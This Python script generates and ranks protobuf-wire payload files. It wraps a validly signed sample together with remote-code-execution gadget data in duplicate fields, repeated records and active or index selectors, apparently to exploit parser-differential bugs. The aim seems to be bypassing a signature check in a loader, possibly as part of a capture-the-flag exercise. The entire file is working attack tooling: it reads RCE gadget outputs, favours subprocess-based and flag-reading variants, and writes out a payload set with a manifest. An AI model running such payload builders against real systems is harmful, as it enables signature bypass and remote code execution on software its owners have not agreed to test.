#!/usr/bin/env python3
"""Build a compact queue for protobuf-wire inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-protobuf-wire-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def varint(value: int) -> bytes:
    if value < 0:
        raise ValueError("negative varint")
    out = bytearray()
    while value >= 0x80:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def key(field_no: int, wire_type: int) -> bytes:
    return varint((field_no << 3) | wire_type)


def fld_bytes(field_no: int, value: bytes) -> bytes:
    return key(field_no, 2) + varint(len(value)) + value


def fld_varint(field_no: int, value: int) -> bytes:
    return key(field_no, 0) + varint(value)


def record(payload_field: int, digest_field: int, payload_value: bytes, digest_value: bytes) -> bytes:
    return fld_bytes(payload_field, payload_value) + fld_bytes(digest_field, digest_value)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    schema = str(rec.get("schema", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if schema == "low_fields":
        value += 20
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"schema:{rec.get('schema')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"wire_shape:{rec.get('wire_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    schemas = [
        ("low_fields", 1, 2, 3, 4, 10),
        ("mid_fields", 5, 6, 7, 8, 20),
        ("named_index_fields", 10, 11, 12, 13, 30),
    ]
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for schema, payload_field, digest_field, active_field, index_field, record_field in schemas:
        for fieldset, payload_name, digest_name in fieldsets:
            valid_record = record(payload_field, digest_field, valid_b64, valid_digest)
            rce_record = record(payload_field, digest_field, rce_b64, valid_digest)
            rows.extend(
                [
                    (schema, "proto_duplicate_fields_valid_then_rce", fieldset, "flat", valid_record + rce_record),
                    (schema, "proto_duplicate_fields_rce_then_valid", fieldset, "flat", rce_record + valid_record),
                    (schema, "proto_repeated_records_valid_then_rce", fieldset, "nested", fld_bytes(record_field, valid_record) + fld_bytes(record_field, rce_record)),
                    (schema, "proto_repeated_records_rce_then_valid", fieldset, "nested", fld_bytes(record_field, rce_record) + fld_bytes(record_field, valid_record)),
                    (
                        schema,
                        "proto_active_next",
                        fieldset,
                        "active",
                        fld_bytes(record_field, valid_record) + fld_bytes(record_field + 1, rce_record) + fld_bytes(active_field, b"next"),
                    ),
                    (
                        schema,
                        "proto_active_current",
                        fieldset,
                        "active",
                        fld_bytes(record_field + 1, rce_record) + fld_bytes(record_field, valid_record) + fld_bytes(active_field, b"current"),
                    ),
                    (
                        schema,
                        "proto_index_one",
                        fieldset,
                        "indexed",
                        fld_bytes(record_field, valid_record) + fld_bytes(record_field + 1, rce_record) + fld_varint(index_field, 1),
                    ),
                    (
                        schema,
                        "proto_index_zero",
                        fieldset,
                        "indexed",
                        fld_bytes(record_field + 1, rce_record) + fld_bytes(record_field, valid_record) + fld_varint(index_field, 0),
                    ),
                    (
                        schema,
                        "proto_name_tagged_active_next",
                        fieldset,
                        "name_tagged",
                        fld_bytes(100, payload_name) + fld_bytes(101, digest_name) + fld_bytes(record_field, valid_record) + fld_bytes(record_field + 1, rce_record) + fld_bytes(active_field, b"next"),
                    ),
                ]
            )

        rows.extend(
            [
                (schema, "proto_full_inner_duplicate_valid_then_rce", "inner", "flat", fld_bytes(payload_field, valid_inner) + fld_bytes(payload_field, rce_inner)),
                (schema, "proto_full_inner_duplicate_rce_then_valid", "inner", "flat", fld_bytes(payload_field, rce_inner) + fld_bytes(payload_field, valid_inner)),
                (schema, "proto_full_inner_records_valid_then_rce", "inner", "nested", fld_bytes(record_field, fld_bytes(1, valid_inner)) + fld_bytes(record_field, fld_bytes(1, rce_inner))),
                (schema, "proto_full_inner_active_next", "inner", "active", fld_bytes(record_field, fld_bytes(1, valid_inner)) + fld_bytes(record_field + 1, fld_bytes(1, rce_inner)) + fld_bytes(active_field, b"next")),
                (schema, "proto_full_inner_index_one", "inner", "indexed", fld_bytes(record_field, fld_bytes(1, valid_inner)) + fld_bytes(record_field + 1, fld_bytes(1, rce_inner)) + fld_varint(index_field, 1)),
            ]
        )

    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for schema, pattern_name, fieldset, wire_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_protobuf_{schema}_{pattern_name}_{fieldset}_{wire_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_protobuf_wire",
                    "rce_variant": variant_name,
                    "schema": schema,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "wire_shape": wire_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in protobuf-wire repeated fields, nested messages, active selectors, and index selectors to target protobuf selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_protobuf_wire_rank"] = idx
        rec["inner_protobuf_wire_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "schemas": {}, "wire_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("schemas", str(rec.get("schema"))),
            ("wire_shapes", str(rec.get("wire_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
